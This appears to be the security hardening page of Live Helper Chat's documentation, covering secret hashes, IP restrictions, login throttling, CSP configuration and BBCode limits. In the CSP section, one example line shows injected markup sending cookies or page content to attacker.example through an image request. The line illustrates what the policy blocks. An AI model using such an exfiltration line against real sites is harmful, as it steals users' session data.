---
id: security
title: Security
sidebar_label: Security
---

## Quick security review (`system/update`)

You can run a quick built-in security review of your installation at any time by going to:

> System configuration > Live Helper Chat update information (`system/update`)

The **Status/security checks** table automatically highlights issues sorted by severity (errors first, then warnings, then passing checks) with direct links to the relevant settings. It reviews:

* **Strong secret hash** — checks that [`secrethash`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L12) is at least 50 characters long (see [Secret hash](#secret-hash)).
* **Strong export hash** — checks that `export_hash` is either empty (export disabled) or at least 50 characters long (see [Export hash](#export-hash)).
* **Trusted host** — checks that [`trusted_host_patterns`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L48-L49) is configured (see [Trusted hosts and Site address](#trusted-hosts-and-site-address)).
* **Site address & HTTPS** — checks that [`site_address`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L39) is set and uses `https://` (see [Trusted hosts and Site address](#trusted-hosts-and-site-address)).
* **Auto login** — warns if [auto login](users/auto-login.md) is enabled, flags weak autologin secrets (fewer than 32 characters), and shows the number of predefined login links (`user/autologinconfig`).
* **Debug output** — flags if [`debug_output`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L13) is enabled in `settings/settings.ini.php` (see [Debug](debug.md)).
* **iFrame embedding** — warns if [`allow_iframe`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L40-L41) is enabled (which sets `SameSite=None` on session cookies) and shows the configured `allow_iframe_domain`.
* **Content Security Policy (CSP)** — checks whether [`csp`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L42-L47) is enabled, warns if it is in `report_only` mode (or lists the directives that are report-only when `report_only` is an array), and shows whether violation logging is active (see [Content Security Policy (CSP)](#content-security-policy-csp)).
* **Password policy** — checks minimum password length (`>= 8`), brute force protection ([failed login throttling by IP](#failed-login-throttling-by-ip) or the failed login limit that disables the account), password expiration, and login IP restriction (see [Password requirements](users/password-requirements.md), `user/passwordrequirements`).
* **One login per account** — checks whether [`one_login_per_account`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L27) is enabled in `settings/settings.ini.php`.
* **Back office URL** — checks whether the default `site_admin` back-office URL in [`default_admin_site_access`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L35) has been replaced with a custom site access (see [How to limit/protect back office access](#how-to-limitprotect-back-office-access)).
* **Administrators** — reports the number of enabled administrator accounts and warns if any administrator still has autologin enabled (see [Users](users/users.md), `user/userlist`).
* **Rest API** — reports active API keys, checks whether username/password Rest API login is disabled ([`disable_rest_api_by_user`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L26)), and warns if any API key user can still log in with a password or autologin (see [Rest API](development/rest-api.md), `abstract/list/RestAPIKey`).
* **Mobile app notifications** — warns if [mobile application](mobile.md) / XML API access is enabled (`mobile/settings`).
* **Log files public access** — checks whether `cache/default.log` is writable and verifies from the browser that `cache/default.log` and rotated log files (`default.log.1`–`default.log.5`) are not publicly reachable over HTTP (see [Nginx configuration tips](nginx-configuration-tips.md)).

## Secret hash

Since version 3.97, the secret hash was too weak for modern security purposes. If you have an existing installation, I suggest changing it to a string of at least 50 characters. 80 characters is recommended, and the string should include special characters.

```
https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L12
```

## Trusted hosts and Site address

In version 3.97, there are a few new settings. If you are missing them, you can add them to your `settings/settings.ini.php` file under the `site` section.

It will avoid Live Helper Chat in some circumstances generate URL pointing to third party website.

```shell
'site_address' => 'https://demo.livehelperchat.com',
'trusted_host_patterns' => [
     '^demo\.livehelperchat\.com$', // Explicit domain
     '^.+\.livehelperchat\.com$',   // Any subdomain
],
```

Location in default configuration

```
https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L39
https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L48-L49
```

## How to limit/protect back office access

Few things

* Remove `index.php` from [URL](development/remove-index-php.md) and enable [`strict_url`](development/remove-index-php.md#allowing-only-one-url-form-strict_url). Without `strict_url`, the back office can also be opened by other URLs, e.g. `/index.php/site_admin/user/login`, which path based rules may not match.
* Limit what URL's are exposed to the [public, nginx example](nginx-configuration-tips.md)
* Disable mobile app access. In `mobile/settings` do not enable `Enable mobile application and mobile notifications`
* Disable [`disable_rest_api_by_user`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L26) It will disable mobile app also.
* Limit Rest API, group chat API and `site_admin` via Apache. See [Restricting access by IP in Apache](#restricting-access-by-ip-in-apache).
* Limit Rest API, group chat API and `site_admin` via Nginx. See [Restricting back office and REST API access by IP](nginx-configuration-tips.md#restricting-back-office-and-rest-api-access-by-ip) for a full example.
* Note: Public REST API endpoints (`isonline`, `isonlinechat`, `isonlinedepartment`, `isonlineuser`, `onlineimage`, `lang`, `addmsguser`, `closechatasvisitor`) live under `/restapipublic/`, so restricting `/restapi/` (e.g. matching only the exact `restapi` path segment `~*(^|/)restapi(/|$)` in Nginx) keeps `/restapipublic/` and `/widgetrestapi/` working. Calls still hitting the deprecated `/restapi/*` paths are logged in the Audit log under the `depreciations` category.
* Note: Besides the `restapi` module, the `groupchat` module (`groupchat/sync`, `groupchat/addmessage`) also authenticates REST API credentials, so restrict it the same way. `restapipublic/addmsguser` accepts REST API credentials only as an alternative to the visitor chat hash, so it must stay public.
* Change default back office url `site_admin` to something else. This step has to be done after an installation. Before doing any changes please [disable cache](debug.md#disabling-cache)
  * Change `site_admin` to something else in https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L35
  * Change `site_admin` to something else in https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L97
  * Change `site_admin` to something else in https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L790
* [Clear cache](system/clearing-cache.md) after those steps

### Restricting access by IP in Apache

Add this to the server or virtual host configuration. `<LocationMatch>` does not work in `.htaccess`. Replace `192.168.1.2` with your own IP.

```apacheconf
# Back office, Rest API and group chat API. Public endpoints live under /restapipublic/ and /widgetrestapi/
# groupchat/sync and groupchat/addmessage also accept REST API credentials
<LocationMatch "(^|/)(site_admin|restapi|groupchat)(/|$)">
    Require ip 192.168.1.2
</LocationMatch>

# Exception, e.g. SSO for CRM. Has to be after the rule above
<LocationMatch "^/site_admin/ssoprovider/">
    Require ip 192.168.1.2 192.168.1.3
</LocationMatch>
```

* Enable [`strict_url`](development/remove-index-php.md#allowing-only-one-url-form-strict_url) as well. These rules do not match a path with encoded slashes, such as `/x%2Findex.php%2Fsite_admin%2Fuser%2Flogin`.
* Start exceptions with `^`. Without it, `/site_admin/user/login/site_admin/ssoprovider/` would also match the exception.
* If you changed the default `site_admin` back office URL, replace `site_admin` with your own value.

If Apache is behind a proxy or a load balancer, it sees the proxy IP instead of the visitor IP. Enable `mod_remoteip` and list only your own proxies:

```apacheconf
RemoteIPHeader X-Forwarded-For
# IP or range of your proxy or load balancer
RemoteIPInternalProxy 10.0.0.5
```

:::warning
Do not allow access by checking the `X-Forwarded-For` header directly, e.g. `SetEnvIf X-Forwarded-For "192.168.1.2" ...` with `Require env ...`. Anyone can send this header. An earlier version of this page had such an example, so if you copied it, replace it with the rules above.
:::

Check from an IP which is not allowed. All of these have to return `403` or `404`:

```shell
curl -s -o /dev/null -w '%{http_code}\n' https://example.com/site_admin/user/login
curl -s -o /dev/null -w '%{http_code}\n' https://example.com/index.php/site_admin/user/login
curl -s -o /dev/null -w '%{http_code}\n' https://example.com/webhooks/incoming/index.php/site_admin/user/login
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-For: 192.168.1.2' https://example.com/site_admin/user/login
```

## Blocking search engines (`robots.txt`)

Live Helper Chat is an application, not a content site. Nothing in it (chat transcripts, widget pages, back office, REST API) should be crawled or indexed. It ships with a `robots.txt` in the web root (`lhc_web/robots.txt`) that blocks all crawlers:

```text
User-agent: *
Disallow: /
```

* Embedding the widget on other websites is not affected. The widget loads in the visitor's browser, not through a crawler.
* If your installation is missing this file (older versions or custom deployments), create `robots.txt` with the content above in the same directory as `index.php`.
* If Live Helper Chat is installed in a subfolder of another website (e.g. `https://example.com/lhc_web/`), crawlers only read `robots.txt` from the domain root. Add `Disallow: /lhc_web/` to the main site's `robots.txt` instead.

:::tip
`robots.txt` is a request to well-behaved crawlers, not access control. Anyone can read it, and malicious bots ignore it.

* Do not list secret paths in it, such as a custom back-office URL (see [How to limit/protect back office access](#how-to-limitprotect-back-office-access)). `Disallow: /` already covers everything without revealing any path.
* A URL blocked by `robots.txt` can still appear in search results (without content) if other sites link to it. To keep pages out of the index, you can also send an `X-Robots-Tag` header. Crawlers only see this header on pages they are allowed to fetch. So if pages are already indexed, temporarily remove `Disallow: /` until they drop out, or use the search engine's removal tool (e.g. Google Search Console). Nginx example:

```nginx
add_header X-Robots-Tag "noindex, nofollow" always;
```

Apache example:

```apacheconf
Header always set X-Robots-Tag "noindex, nofollow"
```

* To really protect the back office and APIs, restrict access by IP as described above.
:::

## Failed login throttling by IP

Available since version 5.07.

Live Helper Chat can block an IP address for a while after too many failed logins from it. This slows down password guessing without disabling any operator account.

Configure it in:

> System configuration > Users > Password requirements (`user/passwordrequirements`) > Failed login throttling by IP

| Setting | Default | Description |
|---|---|---|
| Failed logins or password reset requests from one IP before it is blocked | empty (off) | Empty or `0` turns throttling off. We recommend `10`. |
| Count failed logins in the last X minutes | `15` | Failures older than this are not counted. |
| Block the IP for X minutes | `15` | How long the IP stays blocked. |
| Never throttle these IP addresses | empty | IP addresses or ranges that are never blocked, separated by commas. Supports the same formats as the login IP restriction (`1.2.3.*`, `1.2.3.0/24`, `1.2.3.0-1.2.3.255`). |

### How it works

* Failed logins are counted per IP address for any username, including usernames that do not exist. This also covers attacks that try one password against many usernames.
* Password reset requests (`user/forgotpassword`) are counted too, for any e-mail address. Failed logins and reset requests are counted separately, each against the same limit.
* When either count reaches the limit, the IP can neither log in nor request a password reset until the block ends. After the block, counting starts again from zero.
* A blocked IP is refused before the password is checked, so even a correct password is rejected during the block. The response says how many minutes are left and includes a `Retry-After` HTTP header. It does not reveal whether the username or e-mail exists.
* The account itself is never disabled, so nobody can lock an operator out just by knowing their username.

Throttling applies to:

* Back office login (`user/login`)
* Password reminder (`user/forgotpassword`)
* [Mobile application](mobile.md) and XML API logins
* [Rest API](development/rest-api.md) requests that use a username and password. Requests with an API key are not throttled.

### Throttling or disabling the account

**Maximum number of failed logins before account is disabled** in the same form disables the account until an administrator enables it again. Anyone who knows a username can use it to lock that operator out, so we recommend IP throttling instead and leaving that setting at `0`.

### Audit

Throttling events are listed in:

> System configuration > Audit > Login history (`audit/loginhistory`)

* Failed logins with an unknown username are shown with user ID `-` and the message *Unknown user.* The typed username is not stored, because people sometimes type their password into the username field.
* Password reset requests are shown as *Password reset requested.*, with *Unknown e-mail.* when no account matches. The e-mail itself is not stored.
* The start of each block is shown with a block icon, for example *IP blocked for 15 minute(s) after 10 failed logins in 15 minute(s).* Requests refused during a block are not logged, so an ongoing attack does not fill the table.

### Things to check

* **Shared IP addresses.** If many operators share one public IP (an office network or a VPN), their failed logins add up. A few mistyped passwords at the same time can block everyone behind that IP. Add such networks to **Never throttle these IP addresses**.
* **Reverse proxy or load balancer.** Throttling uses the client IP Live Helper Chat detects. Behind a proxy, enable `proxy_mode` and set `trusted_proxies` in `settings/settings.ini.php`. Otherwise all requests appear to come from the proxy IP, and one attacker can block everyone.
* **Database update.** Version 5.07 adds an `ip_type_ctime` index to the `lh_users_login` table for these lookups. Run the database update (`system/update`) after upgrading.

## Export hash

As with `secrethash`, the same situation applies to the `Export hash`.

The Export hash can be changed in:

> System configuration > Live Help configuration > Chat configuration > Misc > Chats export secret hash

Set it to a length of at least 50 characters.

## Content Security Policy (CSP)

Live Helper Chat sends a `Content-Security-Policy` HTTP header on private (permission-protected) and back-office routes.

* `frame-ancestors 'self'` (plus `allow_iframe_domain` if configured) is sent on all permission-protected and `site_admin` routes to prevent clickjacking, together with `X-Content-Type-Options: nosniff` (prevents MIME-sniffing) and `Referrer-Policy: strict-origin-when-cross-origin` (prevents leaking admin paths, chat IDs, and query parameters in `Referer` headers).
* On routes that require user permissions, `script-src`, `style-src`, `connect-src`, `worker-src`, `img-src`, `object-src`, `base-uri`, and `form-action` directives are also enforced by default to restrict where JavaScript, CSS, AJAX/WebSocket requests, Web Workers, images, plugins/objects, base URLs, and form submissions can be loaded from or sent to.

### Configuration in `settings/settings.ini.php`

CSP is enabled by default even if the [`csp`](https://github.com/LiveHelperChat/livehelperchat/blob/5cc78ea50bb5dcbce325f3cee61d21f7aa04e5d5/lhc_web/settings/settings.ini.default.php#L42-L47) block is not yet present in your `settings/settings.ini.php`. To customize or disable it, add the `csp` array under the `site` section:

```php
'csp' => array(
    'enabled' => true,
    'report_only' => false,
    'log_violations' => true,
    'script_src' => "'self' 'unsafe-inline' 'unsafe-eval' https://maps.googleapis.com",
    'style_src' => "'self' 'unsafe-inline' https://fonts.googleapis.com",
    'connect_src' => "'self' https://maps.googleapis.com",
    'worker_src' => "'self' blob:",
    'img_src' => "'self' data: blob: https://maps.gstatic.com https://maps.googleapis.com",
    'object_src' => "'none'",
    'base_uri' => "'self'",
    'form_action' => "'self'",
),
```

How each setting works:

* `enabled` — set to `false` to disable `script-src`, `style-src`, `connect-src`, `worker-src`, `img-src`, `object-src`, `base-uri`, and `form-action` (`frame-ancestors`, `X-Content-Type-Options`, and `Referrer-Policy` remain active).
* `report_only` — `false` (default) enforces all directives. `true` sends `script-src`, `style-src`, `connect-src`, `worker-src`, `img-src`, `object-src`, `base-uri`, and `form-action` in `Content-Security-Policy-Report-Only` instead of blocking (useful for troubleshooting custom extensions), while keeping `frame-ancestors` enforced in `Content-Security-Policy`. An array of directive keys (e.g. `['img_src']`) makes only those directives report-only. See [Report-only mode](#report-only-mode).
* `log_violations` — enabled by default (`true`); adds `report-uri` pointing to `audit/logjserror` and stores browser CSP violation reports in the Audit log under the `csp` category (works in both enforced and `report_only` modes). Set to `false` to disable.
* `script_src` — allows external `<script src="...">` files only from the same origin (`'self'`) and Google Maps (`https://maps.googleapis.com`). `'unsafe-inline'` and `'unsafe-eval'` are included because Live Helper Chat templates and AngularJS rely on inline scripts and expression evaluation. Any script from another domain is blocked.
* `style_src` — allows external stylesheets only from `'self'` and `https://fonts.googleapis.com` (injected by the Google Maps JS API), while permitting inline `<style>` tags and `style="..."` attributes (`'unsafe-inline'`).
* `connect_src` — restricts `XMLHttpRequest` (AJAX), `fetch()`, `WebSocket`, `EventSource`, and `sendBeacon()` calls to `'self'` and `https://maps.googleapis.com`.
* `worker_src` — restricts Web Workers to `'self'` and `blob:` (required by voice message MP3/WASM encoding and the Ace editor).
* `img_src` — restricts images (`<img>`, CSS backgrounds, `new Image()`) to `'self'`, `data:` and `blob:` URIs, plus Google Maps tiles and markers (`https://maps.gstatic.com`, `https://maps.googleapis.com`). This blocks injected markup from sending data to external hosts through image requests. If operators need to see images hosted on other domains (e.g. external images in chat or mail messages, avatars), append those origins.
* `object_src` — defaults to `'none'` to block `<object>`, `<embed>`, and `<applet>` elements.
* `base_uri` — defaults to `'self'` to prevent injected `<base>` tags from hijacking relative URLs.
* `form_action` — defaults to `'self'` to prevent redirecting form submissions to external domains.
* Setting any directive (`script_src`, `style_src`, `connect_src`, `worker_src`, `img_src`, `object_src`, `base_uri`, or `form_action`) to an empty string (`''`) omits that directive from the header.

### Report-only mode

In report-only mode the browser does not block anything. It only reports what would have been blocked. With `log_violations` enabled, these reports are stored in the Audit log under the `csp` category, so you can see which hosts you need to allow before enforcing a rule.

`report_only` accepts three kinds of values:

| Value | Result |
|---|---|
| `false` or `[]` | All directives are enforced (default). |
| `true` | All directives are report-only. Only `frame-ancestors` stays enforced. |
| `['img_src', ...]` | Only the listed directives are report-only. All other directives stay enforced. |

Use the same keys as in the `csp` array: `script_src`, `style_src`, `connect_src`, `worker_src`, `img_src`, `object_src`, `base_uri`, `form_action`. The dashed form (`img-src`) is also accepted.

For example, to test the `img_src` rule while keeping every other rule enforced:

```php
'csp' => array(
    'enabled' => true,
    'report_only' => ['img_src'],
    'log_violations' => true,
    // ...
),
```

Live Helper Chat then sends two headers:

```text
Content-Security-Policy: frame-ancestors 'self'; script-src ...; style-src ...; connect-src ...; worker-src ...; object-src 'none'; base-uri 'self'; form-action 'self'; report-uri /site_admin/audit/logjserror
Content-Security-Policy-Report-Only: img-src 'self' data: blob: https://maps.gstatic.com https://maps.googleapis.com; report-uri /site_admin/audit/logjserror
```

To report on more than one directive, list them all, for example `['img_src', 'connect_src']`. When you have added the hosts you need, set `report_only` back to `false` (or `[]`) to enforce the rules again.

The security overview in `system/update` shows **Report-only** when `report_only` is `true`. When it is an array, it shows **Enabled** together with the report-only directives (for example **Report-only: img-src**).

### Adding external domains

If your installation uses features or extensions that communicate with external origins from the browser, append those origins to the corresponding directive in `settings/settings.ini.php`:

* **NodeJS / Centrifugo / WebSocket helper** on a separate subdomain or port: add its origin (for example `wss://ws.example.com`) to `connect_src`.
* **Custom admin themes, fonts, CDNs, or extensions**: add their domains to `script_src`, `style_src`, or `connect_src` as needed.
* **External images** (avatars, images in chat or mail messages, extension assets): add their domains to `img_src`. See [Image sources (`img_src`)](#image-sources-img_src).

### Image sources (`img_src`)

By default, the back office can load images only from these sources:

```php
'img_src' => "'self' data: blob: https://maps.gstatic.com https://maps.googleapis.com",
```

* `'self'` — images served by your Live Helper Chat installation (uploaded files, user photos, theme images).
* `data:` and `blob:` — inline images and images created in the browser (pasted screenshots, image previews, canvas exports).
* `https://maps.gstatic.com` and `https://maps.googleapis.com` — Google Maps tiles and markers (online visitors map).

This rule also blocks a common way of stealing data through injected HTML. If an attacker manages to inject markup into an admin page, they cannot send cookies or page content to their own server using `new Image().src = 'https://attacker.example/?data=...'`. Script tags and `fetch()` calls to external hosts are already blocked by `script_src` and `connect_src`.

Images from other hosts do not load in the back office. Examples are `[img]` tags pointing to external URLs, remote images in mail messages, Gravatar or other external avatars. The browser shows a broken image, and the violation is logged in the Audit log under the `csp` category when `log_violations` is enabled.

#### Allowing specific hosts

Append the domains you need, keeping the default sources:

```php
'img_src' => "'self' data: blob: https://maps.gstatic.com https://maps.googleapis.com https://secure.gravatar.com https://cdn.example.com",
```

Wildcards for subdomains are supported, for example `https://*.example.com`.

#### Allowing images from any host

If operators need to see images from arbitrary domains (for example, images embedded in incoming e-mails), allow all hosts. `*` matches network URLs only, so keep `data:` and `blob:`:

```php
'img_src' => "* data: blob:",
```

To allow any host over HTTPS only:

```php
'img_src' => "'self' https: data: blob:",
```

You can also remove the restriction completely by omitting the directive:

```php
'img_src' => '',
```

:::warning
Allowing images from any host makes injected markup able to send data to external servers through image requests again. Prefer listing specific hosts. If you are unsure what to allow, set `'report_only' => ['img_src']` for a while (only `img-src` becomes report-only, other directives stay enforced) and check which image hosts appear in the Audit log under the `csp` category.
:::

### Per-view CSP rules in `module.php`

Individual module views (including custom extensions) can append origins only for that specific route by defining a `csp` array in `$ViewList` inside `module.php`. For example, `system/update` allows `https://livehelperchat.com` in `connect_src` only on the update page rather than globally:

```php
$ViewList['update'] = array(
    'params' => array(),
    'uparams' => array('action','scope'),
    'functions' => array( 'performupdate' ),
    'csp' => array(
        'connect_src' => 'https://livehelperchat.com'
    )
);
```

## Blocking BBCode tags for visitors

Visitors can include [BBCode](chat/bbcode.md) tags directly in chat messages. Disabling tags that visitors do not need reduces the risk of external tracking images (`[img]`), phishing or malicious links (`[url]`), unwanted embeds (`[youtube]`), or spoofed interactive elements in the operator back office.

You can configure BBCode restrictions in:

> System configuration > Live Help configuration > Automation > BBCode configuration (`system/bbcode`)

For each BBCode tag you can independently check:

* **Disable for visitor messages** — prevents the tag from being rendered in visitor messages and hides it from the visitor BBCode toolbar.
* **Disable for operator messages** — prevents the tag from being rendered in operator messages and hides it from the operator editor toolbar.

Common tags to consider disabling for visitors if you do not need them:

* `[img]` — prevents visitors from embedding external images (which can leak operator IP addresses or trigger external requests).
* `[url]` — disables clickable `[url]` links from visitors.
* `[youtube]` — prevents embedded YouTube iframes.
* `[paypal]`, `[link_trigger]`, `[button_action]`, `[survey]`, `[fupload]`, `[baseurl]`, `[loc]` — interactive or system-oriented tags generally meant for operators/bots rather than visitors.

### Whitelisting allowed URL domains for visitors

Under the `[url]` option on the same **BBCode configuration** page, you can configure a domain whitelist for visitor messages:

```text
example.com,support.example.org||⚠️ Disallowed Link ⚠️: {url}
```

* List allowed domains separated by commas (subdomains of listed domains are also allowed).
* Append `||` followed by a message template containing `{url}` as the placeholder.
* Any URL in a visitor message that does not match the whitelist is automatically defanged (`https[:]//` and `[.]`) and displayed with your placeholder instead of a clickable link.

## Exposing environment information (`expose_env`)

To avoid exposing server paths, environment variables, `$_SERVER` contents, database configuration (`SHOW variables`), and `phpinfo()` in the back office (`audit/configuration`), those sections are hidden by default — even for users with the `lhaudit -> see_system` permission.

They are only displayed when `expose_env` is configured in `settings/settings.ini.php` under the `site` section with explicit allowed IP addresses or IP ranges, and the current operator's IP matches:

```php
'expose_env' => '', // Default: hidden for all IPs. E.g. '127.0.0.1,192.168.1.0/24'
```

Leave `expose_env` empty (`''`) in production, or restrict it strictly to trusted administrator IPs while troubleshooting. See [Debugging Application: Exposing Environment Information](debug.md#exposing-environment-information-expose_env) for supported IP range formats and usage details.
